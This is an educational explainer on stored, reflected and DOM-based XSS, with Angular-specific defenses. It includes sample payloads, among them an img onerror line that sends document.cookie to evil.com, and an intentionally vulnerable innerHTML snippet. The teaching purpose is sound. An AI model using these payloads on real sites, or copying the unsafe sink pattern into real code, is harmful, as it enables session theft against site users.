# XSS Taxonomy: Stored, Reflected, and DOM-Based

> **The Mental Model: The Sabotaged Recipe Book**
> Imagine your browser is a very obedient chef who blindly cooks whatever recipe is printed on the page. **XSS (Cross-Site Scripting)** is when an attacker slips *"also, hand over all the cookies in the pantry"* into the recipe—and the chef happily obeys because it looks like your kitchen's own handwriting.

---

## 1. Stored XSS (Persistent) — The Poisoned Well

Stored XSS happens when malicious input is **saved in your database** (comments, usernames, profile bios) and served to every user who loads that page.

* **How it works under the hood:**
  1. Attacker submits `<img src=x onerror="fetch('https://evil.com?c='+document.cookie)">` as their bio.
  2. Backend saves it raw.
  3. Victim opens the profile page → server renders the raw HTML → browser executes the script.
* **Blast radius:** **Maximum.** One payload hits every visitor, no phishing link required.

```html
<!-- Server renders raw DB value into template -->
<div class="bio"><img src="x" onerror="stealSession()"></div>
<!-- Browser: "Image failed to load! Better run onerror()!" -->
```

> **💡 Aha! #1: `<script>` tags aren't the only villains**
> Modern browsers won't execute `<script>` tags injected via `innerHTML`, so devs relax. Meanwhile, `<img src=x onerror=...>`, `<svg onload=...>`, and `<a href="javascript:...">` still fire happily.

---

## 2. Reflected XSS (Non-Persistent) — The Boomerang

Reflected XSS happens when malicious input in an **HTTP request** (usually a URL query parameter) is **immediately echoed back** in the server's HTML response without escaping.

* **How it works under the hood:**
  1. Attacker crafts a link: `https://shop.com/search?q=<svg onload=alert(1)>`
  2. Victim clicks the link (phishing email, Slack, DM).
  3. Server returns: `<h1>Results for: <svg onload=alert(1)></h1>`
  4. Browser executes it in the victim's origin.

> **⚠️ Gotcha: "Nobody clicks weird URLs" is not a security strategy**
> Attackers wrap payloads in URL shorteners or legitimate-looking marketing redirects. One click is all it takes.

---

## 3. DOM-Based XSS — The Inside Job

DOM-based XSS happens **entirely in the browser**. The server doesn't even see the payload—your own client-side JavaScript reads an untrusted **Source** (like `location.search` or `location.hash`) and writes it into a dangerous **Sink** (like `innerHTML`).

```typescript
// ❌ Classic DOM XSS: server never sees what's after '#'
const tab = location.hash.slice(1);
document.getElementById('title')!.innerHTML = tab;
// URL: https://app.com/#<img src=x onerror=alert('pwned')>
```

* **Angular angle:** Angular auto-escapes `{{ value }}` and sanitizes `[innerHTML]` via `DomSanitizer`. You only open the door when you call `bypassSecurityTrustHtml()` on untrusted input or touch native DOM APIs (`elementRef.nativeElement.innerHTML = ...`).

> **💡 Aha! #2: Server-side WAFs are blind to `#hash` payloads**
> Anything after `#` in a URL is **never sent to the server**. A Web Application Firewall (WAF) can't block what it never receives—only clean client-side code (using `textContent` instead of `innerHTML`) stops it.

---

## 4. Defense-in-Depth: How to Actually Stop It

1. **Use safe sinks by default:** `textContent` / Angular `{{ interpolation }}` instead of `innerHTML`.
2. **Never trust `bypassSecurityTrustHtml()`** unless you sanitized the HTML first (e.g., with DOMPurify).
3. **Lock down cookies:** Set `HttpOnly` on session cookies so even if XSS fires, `document.cookie` comes up empty.
4. **Ship a strict CSP (Content Security Policy):** Block inline scripts (`script-src 'self'`) so injected payloads can't execute.

---

## 5. Quick Comparison

| Type | Where Payload Lives | Server Involved? | Delivery Mechanism |
| :--- | :--- | :--- | :--- |
| **Stored** | Database | Yes (stores & serves) | Victim just visits the page |
| **Reflected** | URL / Request | Yes (echoes back) | Victim clicks a crafted link |
| **DOM-Based** | URL / Client State | **No** (client-only) | Victim clicks link or triggers client flow |
